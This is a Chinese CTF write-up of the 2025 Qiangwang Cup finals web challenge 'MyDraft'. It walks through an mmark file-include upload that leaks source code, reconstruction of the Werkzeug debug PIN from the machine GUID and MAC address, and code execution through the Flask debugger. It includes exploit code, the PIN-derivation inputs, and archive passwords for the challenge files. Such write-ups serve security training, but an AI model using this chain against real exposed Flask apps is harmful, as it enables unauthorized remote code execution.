---
赛事: 强网杯（第九届）
年份: 2025
阶段: 决赛
题目: MyDraft
方向: Web
来源: https://xz.aliyun.com/, https://github.com/CTF-Archives/2025-qwbs9-final
抓取时间: 2026-12-13
完整度: 完整
---

# MyDraft / RW · Web（mmark 文件包含读源码 → Flask 调试 PIN 破解 → RCE）

> **注意**：线下赛官方未公开正式题面文本。以下为据公开题解（cycloctane，先知社区 2025-12-30）还原的信息。

## 题目形态

- Real World 方向，下发一台带快照的 Windows 虚拟机。
- 虚拟机内跑 **phpstudy**（nginx 监听 80、php-cgi 监听本地 9000、python 应用监听本地 5000）；nginx 只把请求反代给 python 应用，**php 部分完全没用到**（干扰项）。
- 应用位于 `C:\mydraft`，Flask，入口：

```python
from at import create_app
app = create_app()
app.__module__ = "random_string"
app.run(host='0.0.0.0', port=5000, debug=True)
```

- 源码基本对应开源项目 **ietf-tools/author-tools**（`https://github.com/ietf-tools/author-tools`），diff 后 python 部分几乎一致。
- 附件虚拟机与台上靶机的差异只有两处：`run.py` 里 `app.__module__` 的随机字符串不同、网卡配置不同。

## 目标

拿到靶机 shell / 弹出计算器（RW 判定）。

> **附件**：线下赛官方未在 GitHub 公开附件。全部赛题附件由 @雾島风起時 提供，共享于百度网盘 `https://pan.baidu.com/s/53vxptLorTbbBJHrAPchfLw`。RW 题目压缩包密码 `qwb2025_433db40863f4297994e976ae96c78344`，AWDU-fox 压缩包密码 `qwb2025_0beada07e3af90ad163525043a08a425`。

## 分析

### 1. 切入点：`mmark` 的文件包含

应用会 `subprocess` 调外部程序，环境里可用的有：`iddiff`、`mmark`、`id2xml`、`xml2rfc`、`svgcheck`。

`mmark` 支持文件包含语法 `{{filename}}`（见 https://mmark.miek.nl/post/syntax/#including-files ）。上传接口只对**文件名**做了 `secure_filename()`，**对内容不做任何过滤** —— 直接上传一个含

```
<{{run.py}}
```

的 markdown（放在代码块 `%%%` / `{mainmatter}` 里，否则 mmark 报错），再 `POST /api/render/xml` 让它转成 XML，返回结果里就带出了 `run.py` 的内容。响应体给的 `/uploads/....` URL 可以直接读。

于是拿到 `app.__module__` 的随机字符串：

```python
re.search(r'app\.__module__ = "([^"]+)"', content)
```

### 2. 完整读文件脚本（原文）

```python
BASE_URL = URL.build(scheme="http", host="192.168.153.13", port=80, path="/")
md = (
  "%%%\n"                       # mmark 文档头
  "title = \"x\"\n"
  "abbrev = \"x\"\n"
  "ipr = \"trust200902\"\n"
  "area = \"Internet\"\n"
  "submissiontype = \"IETF\"\n"
  "[[author]]\ninitials = \"A\"\nsurname = \"B\"\nfullname = \"C\"\n"
  "%%%\n{mainmatter}\n<{{run.py}}\n"
)
resp = sess.post(BASE_URL / "api/render/xml",
                 files={"file": ("draft.md", md, "text/markdown")})
urlpath = URL(resp.json()["url"]).path.replace("\\", "/").replace("C:/mydraft/uploads/", "")
```

### 3. 破 Flask 调试 PIN

Flask 开了 `debug=True`，拿到交互式调试器就等于 RCE。werkzeug **3.1.3** 的 PIN 生成需要：

```python
public_bits  = [username, modname, type(app).__name__, mod.__file__]
private_bits = [str(uuid.getnode()), get_machine_id()]
```

- Windows 的 `get_machine_id()` 读注册表 `HKLM\SOFTWARE\Microsoft\Cryptography` 的 `MachineGuid`；
- `uuid.getnode()` = 网卡 MAC 转整数。

虚拟机与台上靶机的 `MachineGuid` 一致（同一份镜像），但 **MAC 会变** —— 台上需要从交换机侧 arp 表读靶机（`192.168.111.110`）的 MAC。

虚拟机内实测到的输入：

```python
public_bits  = ["Administrator", "random_string", "Flask", None]
private_bits = [str(345043716183), "1dc7ed7e-cea1-4830-a721-f5a469c1a74f"]
# -> PIN = 110-895-084
```

`generate_pin()` 即 werkzeug 标准算法：`sha1` 链式过 `public_bits + private_bits` + `b"cookiesalt"`，再对 `b"pinsalt"` 取 `f"{int(hex,16):09d}"[:9]`，按 **5/4/3** 分组加连字符。

### 4. 拿到调试器 → 执行命令

1. `POST /api/abnf/parse` 传空 body，触发 `NotFoundError`（缺命令），返回 500 调试页；
2. 正则 `<div class="frame" id="frame-(\d+)">` 取 `frm`，`\s+SECRET = "([^"]+)";` 取 `s`；
3. `GET /api/abnf/parse?__debugger__=yes&cmd=pinauth&s=<s>&pin=<pin>` → 200；
4. `cmd=import os;os.system("calc")` → 弹计算器。

现场只有 3–4 队做出本题。

## 脚本

- `exp.py`：一键（改 `TARGET_IP` / `TARGET_MAC`）——读 run.py → 算 PIN → 认证 → 执行命令

## flag

> Real World 题，判定为弹计算器 / 拿到 shell，无 CTF flag。

## 备注

- 出处：https://xz.aliyun.com/ 先知社区《2025强网杯S9决赛RealWorld MyDraft》（cycloctane，2025-12-30 01:13，阅读时长 21 分钟）。
